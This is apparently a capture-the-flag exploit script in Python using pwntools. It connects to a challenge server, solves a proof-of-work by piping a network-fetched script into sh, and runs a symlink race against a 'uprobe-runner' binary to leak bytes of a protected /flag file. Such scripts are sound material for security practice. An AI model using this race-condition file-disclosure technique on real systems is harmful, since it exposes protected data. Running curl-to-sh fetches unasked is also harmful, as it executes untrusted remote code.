#!/usr/bin/env python3
from pwn import *
import subprocess
import re

context.log_level = 'info'

def solve_pow(r):
    """Solve the proof of work"""
    data = r.recvuntil(b'solution:')
    match = re.search(rb'sh -s (s\.[^\s]+)', data)
    if not match:
        log.error("Could not find POW challenge")
        return False

    challenge = match.group(1).decode()
    log.info(f"POW Challenge: {challenge}")

    result = subprocess.run(
        f'curl -sSfL https://pwn.red/pow | sh -s {challenge}',
        shell=True, capture_output=True, text=True, timeout=120
    )
    solution = result.stdout.strip()

    if not solution or not solution.startswith('s.'):
        log.error(f"POW failed")
        return False

    log.info(f"POW solved")
    r.sendline(solution.encode())
    return True

def login(r):
    """Login to the buildroot system"""
    log.info("Waiting for login prompt...")
    r.recvuntil(b'buildroot login:', timeout=60)
    sleep(0.5)

    log.info("Logging in as ctf...")
    r.sendline(b'ctf')

    # Wait for the shell prompt
    r.recvuntil(b'$ ', timeout=10)
    log.info("Logged in!")
    return True

def send_cmd(r, cmd, timeout=5):
    """Send a command and get output"""
    r.sendline(cmd.encode())
    try:
        output = r.recvuntil(b'$ ', timeout=timeout)
        return output.decode()
    except:
        return r.recv(timeout=2).decode()

def main():
    r = remote('136.107.76.27', 5000)

    if not solve_pow(r):
        return

    if not login(r):
        return

    # Try to find uprobe-runner process and read its memory
    print("\n" + "="*50)
    print("Attempting to access uprobe-runner memory")
    print("="*50 + "\n")

    # Start uprobe-runner in a way that keeps running
    # and try to access its memory while it has /flag mapped
    send_cmd(r, 'uprobe-runner /flag 1 2>&1 &')
    sleep(0.5)

    # Check if process is running
    output = send_cmd(r, 'ps aux | grep uprobe')
    print(f"Processes:\n{output}")

    # Try to find the uprobe-runner PID
    output = send_cmd(r, 'pgrep -f uprobe 2>/dev/null || ps aux | grep uprobe | grep -v grep | awk "{print \\$1}"')
    print(f"PID output:\n{output}")

    # Try some attacks with symbolic links
    print("\n" + "="*50)
    print("Attempting symlink tricks")
    print("="*50 + "\n")

    # Create a symlink to /flag
    send_cmd(r, 'ln -sf /bin/busybox /tmp/testbin')

    # Try to create a race - swap files during execution
    # Create a script that rapidly swaps symlink target
    send_cmd(r, '''cat > /tmp/race.sh << 'SCRIPT'
#!/bin/sh
while true; do
    ln -sf /bin/busybox /tmp/race_target
    ln -sf /flag /tmp/race_target
done
SCRIPT
chmod +x /tmp/race.sh''')

    # Run race in background and try uprobe-runner
    send_cmd(r, '/tmp/race.sh &')
    sleep(0.5)

    # Try uprobe-runner multiple times on the racing symlink
    for i in range(5):
        output = send_cmd(r, 'uprobe-runner /tmp/race_target 1 2>&1', timeout=2)
        print(f"Race attempt {i+1}:\n{output}")
        if 'bad magic' in output:
            # Parse leaked bytes
            match = re.search(r'\[(\d+(?:\s+\d+)*)\]', output)
            if match:
                bytes_str = match.group(1)
                print(f"Leaked: {bytes_str}")

    send_cmd(r, 'killall race.sh 2>/dev/null')

    # Interactive mode for more testing
    r.interactive()

if __name__ == "__main__":
    main()
